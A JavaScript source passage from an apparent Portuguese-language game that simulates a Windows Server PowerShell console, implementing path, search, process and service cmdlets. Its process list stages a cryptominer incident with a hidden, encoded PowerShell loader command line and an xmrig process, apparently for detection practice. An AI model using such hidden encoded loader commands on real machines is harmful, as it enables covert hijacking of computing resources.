      const hits = hasWild(p) ? (c.fs.glob(c.env.ctx.cwd, p) || []).map((h) => c.fs.stat(c.fs.abs(c.env.ctx.cwd, h))) : [c.fs.stat(c.fs.abs(c.env.ctx.cwd, p))];
      const t = lower(c.P.PathType || 'any');
      c.out(hits.some((n) => n && (t === 'any' || (t === 'leaf' ? n.t !== 'd' : n.t === 'd'))));
    }
  }, { syn: 'O caminho existe? True/False' });
  const pathInfo = (p) => obj('System.Management.Automation.PathInfo', { Drive: 'C', Provider: 'Microsoft.PowerShell.Core\\FileSystem', ProviderPath: p, Path: p }, { __str: p });
  VIEWS['System.Management.Automation.PathInfo'] = { table: [col('Path', 'Path')] };
  def('Get-Location', 'PSProvider PSDrive Stack! StackName', (c) => {
    if (c.P.Stack) { for (const p of c.ps.locs.slice().reverse()) c.out(pathInfo(p)); return; }
    c.out(pathInfo(c.env.ctx.cwd));
  }, { alias: 'gl pwd', syn: 'Pasta atual' });
  function setLoc(c, target) {
    const fs = c.fs;
    const t = fmtValue(target);
    if (/^(hklm|hkcu|cert|wsman|function|variable|alias|env):\\?/i.test(t)) { c.note('(o provedor ' + t.split(':')[0].toUpperCase() + ': não é simulado no jogo; só o disco C:)'); return false; }
    if (/^[d-z]:\\?$/i.test(t) && !/^c:/i.test(t)) { c.err({ msg: "Cannot find drive. A drive with the name '" + t[0].toUpperCase() + "' does not exist.", kind: 'ObjectNotFound', target: t[0].toUpperCase(), exc: 'DriveNotFoundException', id: 'DriveNotFound' }); return false; }
    const ap = fs.abs(c.env.ctx.cwd, t === '~' ? HOME : t);
    const n = fs.stat(ap);
    if (!n) { c.err(E.notFound(ap)); return false; }
    if (n.t !== 'd') { c.err({ msg: "Cannot find path '" + ap + "' because it does not exist.", kind: 'ObjectNotFound', target: ap, exc: 'ItemNotFoundException', id: 'PathNotFound' }); return false; }
    if (n.denied === true) { c.err(E.denied(ap, 'UnauthorizedAccess')); return false; }
    c.env.ctx.cwd = n.path;
    return true;
  }
  def('Set-Location', 'Path:0 LiteralPath|LP PassThru! StackName', (c) => {
    const t = c.P.Path != null ? c.P.Path : c.P.LiteralPath;
    if (t == null) return;
    if (setLoc(c, t) && c.P.PassThru) c.out(pathInfo(c.env.ctx.cwd));
  }, { alias: 'cd chdir sl', syn: 'Muda de pasta' });
  def('Push-Location', 'Path:0 LiteralPath|LP PassThru! StackName', (c) => { const old = c.env.ctx.cwd; if (c.P.Path == null || setLoc(c, c.P.Path)) c.ps.locs.push(old); }, { alias: 'pushd', syn: 'Empilha a pasta atual' });
  def('Pop-Location', 'PassThru! StackName', (c) => { const p = c.ps.locs.pop(); if (p) c.env.ctx.cwd = p; }, { alias: 'popd', syn: 'Volta para a pasta empilhada' });
  def('Resolve-Path', 'Path:0 LiteralPath|LP Relative!', (c) => { for (const n of resolveNodes(c, pathsOf(c, 'Path'), { force: true })) c.out(c.P.Relative ? '.\\' + relName(c.fs, c.env.ctx.cwd, n.path) : pathInfo(n.path)); }, { alias: 'rvpa', syn: 'Caminho completo' });
  def('Split-Path', 'Path:0 Parent! Leaf! Qualifier! NoQualifier! IsAbsolute! Resolve! LiteralPath|LP', (c) => {
    for (const p of pathsOf(c, 'Path')) {
      const s = String(p);
      if (c.P.Leaf) c.out(s.replace(/[\\/]+$/, '').split(/[\\/]/).pop());
      else if (c.P.Qualifier) { const m = /^([a-z]+:)/i.exec(s); if (m) c.out(m[1]); else c.err({ msg: "Cannot parse path because path '" + s + "' does not have a qualifier specified.", kind: 'InvalidArgument', target: s, exc: 'PSArgumentException', id: 'ParsePathQualifier' }); }
      else if (c.P.NoQualifier) c.out(s.replace(/^[a-z]+:/i, ''));
      else if (c.P.IsAbsolute) c.out(/^[a-z]:\\/i.test(s) || s.startsWith('\\\\'));
      else { const t = s.replace(/[\\/]+$/, ''); const i = Math.max(t.lastIndexOf('\\'), t.lastIndexOf('/')); c.out(i < 0 ? '' : i === 2 && /^[a-z]:/i.test(t) ? t.slice(0, 3) : t.slice(0, i)); }
    }
  }, { syn: 'Pasta ou nome de um caminho' });
  def('Join-Path', 'Path:0 ChildPath:1 AdditionalChildPath:2+ Resolve!', (c) => {
    for (const p of toList(c.P.Path)) {
      let s = fmtValue(p);
      for (const ch of [c.P.ChildPath].concat(c.P.AdditionalChildPath || [])) { if (ch == null) continue; s = s.replace(/[\\/]+$/, '') + '\\' + fmtValue(ch).replace(/^[\\/]+/, ''); }
      c.out(s);
    }
  }, { syn: 'Junta partes de um caminho' });
  def('Get-FileHash', 'Path:0 LiteralPath|LP Algorithm InputStream', (c) => {
    const alg = (c.P.Algorithm ? fmtValue(c.P.Algorithm) : 'SHA256').toUpperCase();
    const len = { SHA1: 40, SHA256: 64, SHA384: 96, SHA512: 128, MD5: 32 }[alg] || 64;
    for (const n of resolveNodes(c, pathsOf(c, 'Path'), { force: true })) {
      if (isDirNode(c.fs, n)) continue;
      if (n.protect && n.bin) { c.err(E.inUse(n.path, 'Get-FileHash', 'FileReadError')); continue; }
      const seed = n.bin ? n.path + n.bin : c.fs.read(n).map((l) => (typeof l === 'string' ? l : l.t)).join('\n');
      c.out(obj('Microsoft.Powershell.Utility.FileHash', { Algorithm: alg, Hash: T.code(alg + seed, len, '0123456789ABCDEF'), Path: n.path }));
    }
  }, { syn: 'Hash de um arquivo' });
  VIEWS['Microsoft.Powershell.Utility.FileHash'] = { table: [col('Algorithm', 'Algorithm', 'l', 15), col('Hash', 'Hash', 'l', 70), col('Path', 'Path')] };
  def('Select-String', 'Pattern:0 Path:1 InputObject SimpleMatch! CaseSensitive! NotMatch! Context AllMatches! List! Quiet! Raw! Include Exclude LiteralPath|LP Encoding', (c) => {
    const pats = toList(c.P.Pattern).map(fmtValue);
    const res = pats.map((p) => (c.P.SimpleMatch ? new RegExp(p.replace(/[.*+?^${}()|[\]\\]/g, '\\$&'), c.P.CaseSensitive ? '' : 'i') : new RegExp(p, c.P.CaseSensitive ? '' : 'i')));
    const test = (s) => res.some((re) => re.test(s)) !== !!c.P.NotMatch;
    const ctx = c.P.Context != null ? toList(c.P.Context).map((x) => toNum(x)) : null;
    const emit = (line, n, path, list) => {
      const shown = path ? relName(c.fs, c.env.ctx.cwd, path) + ':' + n + ':' + line : line;
      const pre = ctx ? list.slice(Math.max(0, n - 1 - ctx[0]), n - 1) : [];
      const post = ctx ? list.slice(n, n + (ctx[1] != null ? ctx[1] : ctx[0])) : [];
      const str = ctx ? pre.map((l) => '  ' + l).concat(['> ' + shown], post.map((l) => '  ' + l)).join('\n') : shown;
      if (c.P.Quiet) return;
      c.out(c.P.Raw ? line : obj('Microsoft.PowerShell.Commands.MatchInfo', { IgnoreCase: !c.P.CaseSensitive, LineNumber: n, Line: line, Filename: path ? path.split('\\').pop() : 'InputStream', Path: path || 'InputStream', Pattern: pats[0], Context: null, Matches: [] }, { __str: str }));
    };
    let any = false;
    if (c.P.Path != null || c.P.LiteralPath != null) {
      for (const n of resolveNodes(c, pathsOf(c, 'Path'), { force: true })) {
        if (isDirNode(c.fs, n)) continue;
        if (n.bin) continue;
        const list = c.fs.read(n).map((l) => (typeof l === 'string' ? l : l.t));
        for (let i = 0; i < list.length; i++) if (test(list[i])) { any = true; emit(list[i], i + 1, n.path, list); if (c.P.List) break; }
      }
    } else {
      const input = c.P.InputObject !== undefined ? toList(c.P.InputObject) : c.input;
      const list = input.map((o) => (isObj(o) && o.__node ? o.FullName : fmtValue(o)));
      list.forEach((s, i) => { if (test(s)) { any = true; emit(s, i + 1, null, list); } });
    }
    if (c.P.Quiet) c.out(any);
  }, { alias: 'sls', syn: 'Procura texto (como grep): Get-Content x.log | Select-String error' });
  VIEWS['Microsoft.PowerShell.Commands.MatchInfo'] = { custom: (grp) => [''].concat(grp.map((m) => m.__str), ['']) };
  def('Compare-Object', 'ReferenceObject|ref:0 DifferenceObject|diff:1 Property IncludeEqual! ExcludeDifferent! PassThru! CaseSensitive! SyncWindow', (c) => {
    const a = toList(c.P.ReferenceObject), b = c.P.DifferenceObject !== undefined ? toList(c.P.DifferenceObject) : c.input;
    const key = (o) => (c.P.Property != null ? toList(c.P.Property).map((p) => fmtValue(getProp(o, fmtValue(p)))).join('\u0001') : fmtValue(o));
    const ka = a.map(key), kb = b.map(key);
    const out = [];
    b.forEach((o, i) => { const j = ka.indexOf(kb[i]); if (j < 0) out.push([o, '=>']); else if (c.P.IncludeEqual) out.push([o, '==']); });
    a.forEach((o, i) => { if (!kb.includes(ka[i])) out.push([o, '<=']); });
    for (const [o, s] of out) c.out(c.P.PassThru ? o : obj('System.Management.Automation.PSCustomObject', { InputObject: o, SideIndicator: s }));
  }, { alias: 'compare diff', syn: 'Diferenças entre duas listas' });

  // =====================================================================
  // Processos
  // =====================================================================
  function procs(env) {
    const { state, dev } = env;
    const sp = DCT.sim.hw.specs(dev);
    const boot = dev.bootAt != null ? dev.bootAt : state.time.hour;
    const up = Math.max(0.2, state.time.hour - boot);
    const list = [];
    const add = (name, pid, o) => list.push(Object.assign({ name, pid, si: 0, user: 'NT AUTHORITY\\SYSTEM', handles: 200 + hash(name + pid) % 600, npm: 12 + hash('n' + name) % 30, pm: 2000 + hash('p' + name + pid) % 20000, ws: 6000 + hash('w' + name + pid) % 30000, cpu: Math.round(up * (1 + hash('c' + name + pid) % 40)) / 100, start: boot, path: 'C:\\Windows\\System32\\' + name + '.exe', company: 'Microsoft Corporation', desc: name, threads: 4 + hash('t' + pid) % 30 }, o));
    add('Idle', 0, { handles: 0, npm: 0, pm: 60, ws: 8, cpu: null, path: null, desc: '', company: null, threads: sp.vcpu });
    add('System', 4, { handles: 6421, npm: 0, pm: 200, ws: 9748, cpu: Math.round(up * 360) / 100, path: null, desc: '', company: null, threads: 290 });
    add('Secure System', 140, { handles: 0, npm: 0, pm: 184, ws: 65488, cpu: null, path: null, company: null, desc: '' });
    add('Registry', 172, { handles: 0, npm: 18, pm: 11380, ws: 68420, cpu: Math.round(up * 30) / 100, path: null, company: null, desc: '' });
    add('smss', 588, { handles: 53, npm: 4, pm: 1084, ws: 1260 });
    add('csrss', 728, { handles: 541, npm: 19, pm: 1912, ws: 5784 });
    add('wininit', 816, { handles: 162, npm: 11, pm: 1440, ws: 7016 });
    add('csrss', 828, { si: 1, handles: 236, npm: 13, pm: 1756, ws: 5200 });
    add('services', 904, { handles: 690, npm: 14, pm: 6012, ws: 11660, desc: 'Services and Controller app' });
    add('lsass', 920, { handles: 1524, npm: 32, pm: 9820, ws: 24316, desc: 'Local Security Authority Process' });
    add('winlogon', 952, { si: 1, handles: 239, npm: 11, pm: 2804, ws: 11040 });
    add('fontdrvhost', 1012, { si: 1, user: 'Font Driver Host\\UMFD-1', handles: 32, npm: 6, pm: 1592, ws: 3608 });
    add('LogonUI', 1088, { si: 1, handles: 409, npm: 24, pm: 11400, ws: 46808, path: 'C:\\Windows\\System32\\LogonUI.exe' });
    for (const [pid, svc] of [[1104, 'DcomLaunch'], [1160, 'RpcSs'], [1240, 'LocalServiceNetworkRestricted'], [1312, 'netsvcs'], [1388, 'LocalService'], [1472, 'NetworkService'], [1556, 'LocalSystemNetworkRestricted'], [1620, 'utcsvc'], [1712, 'wusvcs'], [1876, 'appmodel'], [2032, 'termsvcs'], [2208, 'NetworkServiceNetworkRestricted']]) add('svchost', pid, { user: /Local|Network/.test(svc) ? 'NT AUTHORITY\\' + (/Network/.test(svc) ? 'NETWORK SERVICE' : 'LOCAL SERVICE') : 'NT AUTHORITY\\SYSTEM', cmd: 'C:\\Windows\\system32\\svchost.exe -k ' + svc + ' -p', desc: 'Host Process for Windows Services' });
    add('Memory Compression', 2140, { handles: 0, npm: 0, pm: 1360, ws: 92020, path: null, company: null, desc: '' });
    add('MsMpEng', 3260, { handles: 1050, npm: 108, pm: 241772, ws: 189040, cpu: Math.round(up * 220) / 100, path: 'C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.25090.3000-0\\MsMpEng.exe', desc: 'Antimalware Service Executable' });
    add('NisSrv', 4472, { user: 'NT AUTHORITY\\LOCAL SERVICE', handles: 222, npm: 12, pm: 7812, ws: 11024, path: 'C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.25090.3000-0\\NisSrv.exe', desc: 'Microsoft Network Realtime Inspection Service' });
    add('vmms', 3120, { handles: 1820, npm: 62, pm: 61340, ws: 70212, cpu: Math.round(up * 90) / 100, desc: 'Virtual Machine Management Service' });
    add('vmcompute', 3140, { handles: 342, npm: 18, pm: 8044, ws: 18728, desc: 'Hyper-V Host Compute Service' });
    add('WmiPrvSE', 3680, { user: 'NT AUTHORITY\\NETWORK SERVICE', handles: 420, npm: 19, pm: 12036, ws: 22460, path: 'C:\\Windows\\System32\\wbem\\WmiPrvSE.exe', desc: 'WMI Provider Host' });
    add('msdtc', 4020, { user: 'NT AUTHORITY\\NETWORK SERVICE', handles: 207, npm: 13, pm: 2908, ws: 9940 });
    add('sshd', 3388, { handles: 210, npm: 15, pm: 6060, ws: 12440, path: 'C:\\Windows\\System32\\OpenSSH\\sshd.exe', desc: 'OpenSSH SSH Server', company: null });
    for (const c of vms().ofHost(state, dev.id)) {
      const st = vms().state(state, c);
      if (st === 'shut off' || st === 'crashed') continue;
      const running = st === 'running';
      add('vmwp', 4000 + (hash(c.id) % 3000) * 4, { user: 'NT VIRTUAL MACHINE\\' + vmGuid(c), handles: 1100 + hash(c.id) % 400, npm: 41, pm: 24000 + hash('pm' + c.id) % 9000, ws: 42000 + hash('ws' + c.id) % 30000, cpu: running ? Math.round((state.time.hour - (c.startedAt || boot)) * 36 * c.req.vcpu * 100) / 100 : 0, start: c.startedAt || boot, desc: 'Virtual Machine Worker Process', cmd: '"C:\\Windows\\System32\\vmwp.exe" ' + vmGuid(c) + ' 0x' + (hash('h' + c.id) % 0xffff).toString(16), vm: c, cpuPct: running ? Math.min(100, (c.req.vcpu * 55) / sp.vcpu) : 0 });
    }
    const mn = minerAlive(state, dev);
    if (mn) {
      add('powershell', mn.pid - 37, { handles: 590, npm: 30, pm: 61000, ws: 72000, cpu: 1.2, start: state.time.hour, path: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', cmd: 'powershell.exe -NoP -NonI -W Hidden -Enc ' + ENC, desc: 'Windows PowerShell', loader: true });
      add('xmrig', mn.pid, { handles: 312, npm: 19, pm: 1992216, ws: 2404110, cpu: Math.round(Math.max(1, state.time.hour - mn.openedAt) * 37 * 60 * sp.vcpu) / 100, start: mn.openedAt, path: MINER_DIR + '\\xmrig.exe', cmd: '"' + MINER_DIR + '\\xmrig.exe" --config=' + MINER_DIR + '\\config.json --background', company: null, desc: '', miner: true, cpuPct: 95, threads: sp.vcpu });
    }
    if (DCT.sim.hw.hasGui(dev)) {
      const g = { si: 2, user: 'DC\\Administrator', cpu: 0.4, start: state.time.hour };
      add('dwm', 5512, Object.assign({}, g, { user: 'Window Manager\\DWM-2', handles: 880, npm: 38, pm: 41200, ws: 88100, desc: 'Desktop Window Manager' }));
      add('explorer', 6020, Object.assign({}, g, { handles: 2210, npm: 92, pm: 48800, ws: 131000, path: 'C:\\Windows\\explorer.exe', desc: 'Windows Explorer' }));
      add('ServerManager', 6388, Object.assign({}, g, { handles: 930, npm: 64, pm: 142000, ws: 168000, path: 'C:\\Windows\\System32\\ServerManager.exe', desc: 'Server Manager' }));
      add('rdpclip', 5980, Object.assign({}, g, { handles: 210, npm: 11, pm: 2800, ws: 11800, desc: 'RDP Clipboard Monitor' }));
      add('sihost', 5904, Object.assign({}, g, { handles: 560, npm: 22, pm: 6200, ws: 26800, desc: 'Shell Infrastructure Host' }));
      add('ctfmon', 6100, Object.assign({}, g, { handles: 330, npm: 13, pm: 3600, ws: 17200, desc: 'CTF Loader' }));
    }
    const sp2 = sessPid(env);
    add('sshd', sp2 - 12, { handles: 180, npm: 12, pm: 4096, ws: 9920, cpu: 0.05, start: state.time.hour, path: 'C:\\Windows\\System32\\OpenSSH\\sshd.exe', cmd: '"C:\\Windows\\System32\\OpenSSH\\sshd.exe" -z', company: null, desc: 'OpenSSH SSH Server' });
    add('conhost', sp2 - 4, { handles: 98, npm: 7, pm: 6380, ws: 13072, cpu: 0.02, start: state.time.hour, user: 'DC\\Administrator', cmd: '\\??\\C:\\Windows\\system32\\conhost.exe 0x4', desc: 'Console Window Host' });
    add('powershell', sp2, { handles: 512, npm: 28, pm: 52480, ws: 67040, cpu: 0.81 + (env.session.n || 0) * 0.07, start: state.time.hour, user: 'DC\\Administrator', path: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', cmd: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', desc: 'Windows PowerShell', self: true });
    return list;
  }
  function procObj(env, p, withUser) {
    const o = { Handles: p.handles, NPM: p.npm * 1024, PM: p.pm * 1024, WS: p.ws * 1024, VM: (p.pm * 1024 + 2199023255552), CPU: p.cpu, Id: p.pid, SI: p.si, ProcessName: p.name, Name: p.name, Path: p.path, Company: p.company, Description: p.desc, Product: p.company ? 'Microsoft® Windows® Operating System' : null, StartTime: P.mkDate(p.start, hash('st' + p.pid) % 3600), SessionId: p.si, HandleCount: p.handles, WorkingSet: p.ws * 1024, WorkingSet64: p.ws * 1024, PrivateMemorySize64: p.pm * 1024, Responding: true, MainWindowTitle: '', PriorityClass: p.pid > 4 ? 'Normal' : null, Threads: Array.from({ length: Math.min(4, p.threads) }, (_, i) => 'System.Diagnostics.ProcessThread') };
    if (withUser) o.UserName = p.user;
    return obj('System.Diagnostics.Process', o, { __p: p, __str: 'System.Diagnostics.Process (' + p.name + ')', __alias: { ws: 'WorkingSet', pm: 'PrivateMemorySize64', npm: 'NPM', vm: 'VM', cpu: 'CPU' }, __methods: { kill: (R) => { killProc(R, p, true); return null; } } });
  }
  VIEWS['System.Diagnostics.Process'] = {
    table: [col('Handles', 'Handles', 'r', 7), col('NPM(K)', (o) => Math.round(o.NPM / 1024), 'r', 7), col('PM(K)', (o) => Math.round(o.PM / 1024), 'r', 8), col('WS(K)', (o) => Math.round(o.WS / 1024), 'r', 10), col('CPU(s)', (o) => (o.CPU == null ? '' : o.CPU.toFixed(2)), 'r', 10), col('Id', 'Id', 'r', 6), col('SI', 'SI', 'r', 3), col('ProcessName', 'ProcessName')],
    cls: (o) => (o.__p && o.__p.miner ? 'err' : null),
    sort: 'ProcessName',
  };
  const ESSENTIAL = ['system', 'smss', 'csrss', 'wininit', 'winlogon', 'services', 'lsass', 'secure system', 'registry', 'memory compression', 'idle'];
  /** Encerra um processo; devolve null se ok ou um registro de erro. */
  function killProc(R, p, force) {
    const env = R.env;
    const n = lower(p.name);
    if (ESSENTIAL.includes(n) || p.pid <= 4) return { msg: 'Cannot stop process "' + p.name + ' (' + p.pid + ')" because of the following error: Access is denied', cat: 'CloseError: (System.Diagnostics.Process (' + p.name + '):Process) [Stop-Process], ProcessCommandException', id: 'CouldNotStopProcess,Microsoft.PowerShell.Commands.StopProcessCommand' };
    if (p.miner) { SEC().killMiner(env.state, env.dev.id); return null; }
    if (p.loader) return null;
    if (p.vm) {
      vms().destroy(env.state, p.vm);
      R.trail.push({ t: '(matar o vmwp.exe desligou a VM ' + vms().name(env.state, p.vm) + ' na hora, como tirar da tomada)', c: 'dim' });
      return null;
    }
    if (n === 'msmpeng' || n === 'nissrv') return { msg: 'Cannot stop process "' + p.name + ' (' + p.pid + ')" because of the following error: Access is denied', cat: 'CloseError: (System.Diagnostics.Process (' + p.name + '):Process) [Stop-Process], ProcessCommandException', id: 'CouldNotStopProcess,Microsoft.PowerShell.Commands.StopProcessCommand' };
    if (p.self || (n === 'sshd' && p.pid !== 3388) || n === 'conhost') { R.exited = true; throw { exit: true, code: 1 }; }
    if (['vmms', 'vmcompute', 'svchost', 'sshd', 'wmiprvse', 'msdtc', 'logonui', 'fontdrvhost'].includes(n)) return { noc: true, msg: '(recusado pelo NOC: ' + p.name + ' é um processo do sistema/Hyper-V; use Restart-Service se precisar)' };
    void force;
    return null;
  }
  def('Get-Process', 'Name|ProcessName:0 Id|PID<int[]> InputObject IncludeUserName! Module! FileVersionInfo! ComputerName', (c) => {
    const all = procs(c.env);
    let list = all;
    if (c.P.Id != null) {
      list = [];
      for (const id of toList(c.P.Id)) { const p = all.find((x) => x.pid === toNum(id)); if (p) list.push(p); else c.err({ msg: 'Cannot find a process with the process identifier ' + fmtValue(id) + '.', kind: 'ObjectNotFound', target: String(id), exc: 'ProcessCommandException', id: 'NoProcessFoundForGivenId' }); }
    } else if (c.P.Name != null) {
      list = [];
      for (const q of toList(c.P.Name)) {
        const re = wildRe(fmtValue(q).replace(/\.exe$/i, ''));
        const hit = all.filter((p) => re.test(p.name));
        if (!hit.length && !hasWild(fmtValue(q))) c.err({ msg: 'Cannot find a process with the name "' + fmtValue(q) + '". Verify the process name and call the cmdlet again.', kind: 'ObjectNotFound', target: fmtValue(q), exc: 'ProcessCommandException', id: 'NoProcessFoundForGivenName' });
        list.push(...hit);
      }
    }
    list = list.slice().sort((a, b) => a.name.toLowerCase().localeCompare(b.name.toLowerCase()) || a.pid - b.pid);
    for (const p of list) c.out(procObj(c.env, p, c.P.IncludeUserName));
    if (c.P.IncludeUserName) c.R.trail;
  }, { alias: 'ps gps', syn: 'Processos: Get-Process | Sort-Object CPU -Descending | Select-Object -First 10' });
  VIEWS['System.Diagnostics.Process#User'] = null;
  def('Stop-Process', 'Id:0<int[]> Name|ProcessName InputObject Force! PassThru!', (c) => {
    const all = procs(c.env);
    let targets = [];
    if (c.P.Id != null) for (const id of toList(c.P.Id)) { const p = all.find((x) => x.pid === toNum(id)); if (p) targets.push(p); else c.err({ msg: 'Cannot find a process with the process identifier ' + fmtValue(id) + '.', kind: 'ObjectNotFound', target: String(id), exc: 'ProcessCommandException', id: 'NoProcessFoundForGivenId' }); }
    else if (c.P.Name != null) for (const q of toList(c.P.Name)) {
      const re = wildRe(fmtValue(q).replace(/\.exe$/i, ''));
      const hit = all.filter((p) => re.test(p.name));
      if (!hit.length) c.err({ msg: 'Cannot find a process with the name "' + fmtValue(q) + '". Verify the process name and call the cmdlet again.', kind: 'ObjectNotFound', target: fmtValue(q), exc: 'ProcessCommandException', id: 'NoProcessFoundForGivenName' });
      targets.push(...hit);
    }
    else targets = (c.P.InputObject !== undefined ? toList(c.P.InputObject) : c.input).map((o) => (isObj(o) && o.__p) || null).filter(Boolean);
    const act = (p, env2) => {
      if (c.whatIf('Stop-Process', p.name + ' (' + p.pid + ')')) return [];
      const r = killProc(c.R, p, c.P.Force);
      if (!r) { if (c.P.PassThru) c.out(procObj(c.env, p)); return []; }
      if (r.noc) { if (env2) return [{ t: r.msg, c: 'dim' }]; c.note(r.msg); return []; }
      if (env2) return P.errLines(c.R, Object.assign({ cmd: 'Stop-Process' }, r), c.node);
      c.err(r);
      return [];
    };
    const others = targets.filter((p) => p.user !== 'DC\\Administrator' && !c.P.Force);
    const mine = targets.filter((p) => !others.includes(p));
    for (const p of mine) act(p);
    if (others.length) c.confirm(others, (p) => ({ title: 'Confirm', lines: ['Are you sure you want to perform the Stop-Process operation on the following item: ' + p.name + '(' + p.pid + ')?'] }), (p, env2) => act(p, env2 || true), { always: true });
  }, { alias: 'kill spps', syn: 'Encerra processo: Stop-Process -Name xmrig -Force' });
  def('Wait-Process', 'Name:0 Id Timeout', () => {}, { syn: 'Espera um processo terminar' });
  def('Start-Process', 'FilePath:0 ArgumentList:1 Verb WorkingDirectory Wait! NoNewWindow! PassThru! WindowStyle Credential', (c) => {
    const f = fmtValue(c.P.FilePath);
    const r = P.resolveCmd(f);
    if (r && r.native) { c.note('(Start-Process ' + f + ' abriria uma janela separada; rode o comando direto)'); return; }
    c.err({ msg: 'This command cannot be run due to the error: The system cannot find the file specified.', kind: 'InvalidOperation', exc: 'InvalidOperationException', id: 'InvalidOperationException' });
  }, { alias: 'saps start', syn: 'Inicia programa' });

  // tasklist / taskkill
  native('tasklist', (c) => {
    const a = c.argv.map(lower);
    const all = procs(c.env);
    let list = all;
    const fi = a.indexOf('/fi');
    if (fi >= 0 && c.argv[fi + 1]) { const m = /^\s*(imagename|pid)\s+eq\s+(.+?)\s*$/i.exec(c.argv[fi + 1]); if (m) list = list.filter((p) => (lower(m[1]) === 'pid' ? String(p.pid) === m[2] : wildRe(m[2]).test(p.name + '.exe'))); }
    if (!list.length) { c.out('INFO: No tasks are running which match the specified criteria.'); return; }
    if (a.includes('/svc')) {
      c.outAll(['', 'Image Name                     PID Services', '========================= ======== ============================================']);
      for (const p of list) c.out(pad(imgName(p), 25) + ' ' + lpad(p.pid, 8) + ' ' + (p.cmd && /svchost/.test(p.name) ? p.cmd.split('-k ')[1].split(' ')[0] : 'N/A'));
      return;
    }
    if (a.includes('/v')) c.note('(/v mostraria também usuário e tempo de CPU — use Get-Process -IncludeUserName)');
    c.outAll(['', 'Image Name                     PID Session Name        Session#    Mem Usage', '========================= ======== ================ =========== ============']);
    for (const p of list) c.out(pad(imgName(p).slice(0, 25), 25) + ' ' + lpad(p.pid, 8) + ' ' + pad(p.si ? 'Console' : 'Services', 16) + ' ' + lpad(p.si, 11) + ' ' + lpad(p.ws.toLocaleString('en-US') + ' K', 12));
  });
  const imgName = (p) => (p.pid === 0 ? 'System Idle Process' : p.path ? p.path.split('\\').pop() : p.name);
  native('taskkill', (c) => {
    const a = c.argv;
    const force = a.some((x) => lower(x) === '/f');
    const im = a.findIndex((x) => lower(x) === '/im'), pd = a.findIndex((x) => lower(x) === '/pid');
    if (im < 0 && pd < 0) { c.out('ERROR: Invalid syntax. Neither /FI nor /PID nor /IM were specified.'); c.out('Type "TASKKILL /?" for usage.'); c.exit = 1; return; }
    const all = procs(c.env);
    const hits = im >= 0 ? all.filter((p) => wildRe(a[im + 1] || '').test(imgName(p))) : all.filter((p) => String(p.pid) === a[pd + 1]);
    if (!hits.length) { c.out('ERROR: The process "' + (im >= 0 ? a[im + 1] : a[pd + 1]) + '" not found.'); c.exit = 128; return; }
    for (const p of hits) {
      if (!force && (p.miner || p.si === 0)) { c.out('ERROR: The process "' + imgName(p) + '" with PID ' + p.pid + ' could not be terminated.'); c.out('Reason: This process can only be terminated forcefully (with /F option).'); c.exit = 1; continue; }
      const r = killProc(c.R, p, force);
      if (r && !r.noc) { c.out('ERROR: The process "' + imgName(p) + '" with PID ' + p.pid + ' could not be terminated.'); c.out('Reason: Access is denied.'); c.exit = 1; continue; }
      if (r && r.noc) { c.note(r.msg); continue; }
      c.out('SUCCESS: The process "' + imgName(p) + '" with PID ' + p.pid + ' has been terminated.');
    }
  });

  // =====================================================================
  // Serviços
  // =====================================================================
  const SVCS = [
    ['AppIDSvc', 'Application Identity', 'Manual', 0], ['BFE', 'Base Filtering Engine', 'Automatic', 1], ['BITS', 'Background Intelligent Transfer Service', 'Manual', 0], ['CryptSvc', 'Cryptographic Services', 'Automatic', 1],
    ['DcomLaunch', 'DCOM Server Process Launcher', 'Automatic', 1, 'nostop'], ['Dhcp', 'DHCP Client', 'Automatic', 1], ['Dnscache', 'DNS Client', 'Automatic', 1, 'nostop'], ['EventLog', 'Windows Event Log', 'Automatic', 1],
    ['gpsvc', 'Group Policy Client', 'Automatic', 1, 'nostop'], ['iphlpsvc', 'IP Helper', 'Automatic', 1], ['LanmanServer', 'Server', 'Automatic', 1], ['LanmanWorkstation', 'Workstation', 'Automatic', 1],
    ['MpsSvc', 'Windows Defender Firewall', 'Automatic', 1], ['msdtc', 'Distributed Transaction Coordinator', 'Automatic', 1], ['Netlogon', 'Netlogon', 'Automatic', 1], ['NlaSvc', 'Network Location Awareness', 'Automatic', 1],
    ['RpcSs', 'Remote Procedure Call (RPC)', 'Automatic', 1, 'nostop'], ['SamSs', 'Security Accounts Manager', 'Automatic', 1, 'nostop'], ['Schedule', 'Task Scheduler', 'Automatic', 1, 'nostop'], ['Spooler', 'Print Spooler', 'Disabled', 0],
    ['ssh-agent', 'OpenSSH Authentication Agent', 'Disabled', 0], ['sshd', 'OpenSSH SSH Server', 'Automatic', 1, 'session'], ['TermService', 'Remote Desktop Services', 'Manual', 0], ['TrustedInstaller', 'Windows Modules Installer', 'Manual', 0],
    ['UsoSvc', 'Update Orchestrator Service', 'Automatic', 1], ['vmcompute', 'Hyper-V Host Compute Service', 'Manual', 1, 'hv'], ['vmicguestinterface', 'Hyper-V Guest Service Interface', 'Manual', 0], ['vmicheartbeat', 'Hyper-V Heartbeat Service', 'Manual', 0],
    ['vmickvpexchange', 'Hyper-V Data Exchange Service', 'Manual', 0], ['vmms', 'Hyper-V Virtual Machine Management', 'Automatic', 1, 'hv'], ['W32Time', 'Windows Time', 'Manual', 1], ['WdNisSvc', 'Microsoft Defender Antivirus Network Inspection Service', 'Manual', 1, 'nostop'],
    ['WinDefend', 'Microsoft Defender Antivirus Service', 'Automatic', 1, 'nostop'], ['Winmgmt', 'Windows Management Instrumentation', 'Automatic', 1], ['WinRM', 'Windows Remote Management (WS-Management)', 'Automatic', 1], ['wuauserv', 'Windows Update', 'Manual', 1],
  ];
  function services(env) {
    const ws = winState(env);
    const list = SVCS.map(([name, disp, start, run, flag]) => ({ name, disp, start: ws.mode[name] || start, run: ws.svc[name] != null ? ws.svc[name] : !!run, flag }));
    if (DCT.sim.virt && DCT.sim.virt.clusterOf(env.state, env.dev.id)) list.push({ name: 'ClusSvc', disp: 'Cluster Service', start: 'Automatic', run: true, flag: 'hv' });
    return list.sort((a, b) => a.name.toLowerCase().localeCompare(b.name.toLowerCase()));
  }
  function svcObj(s) {
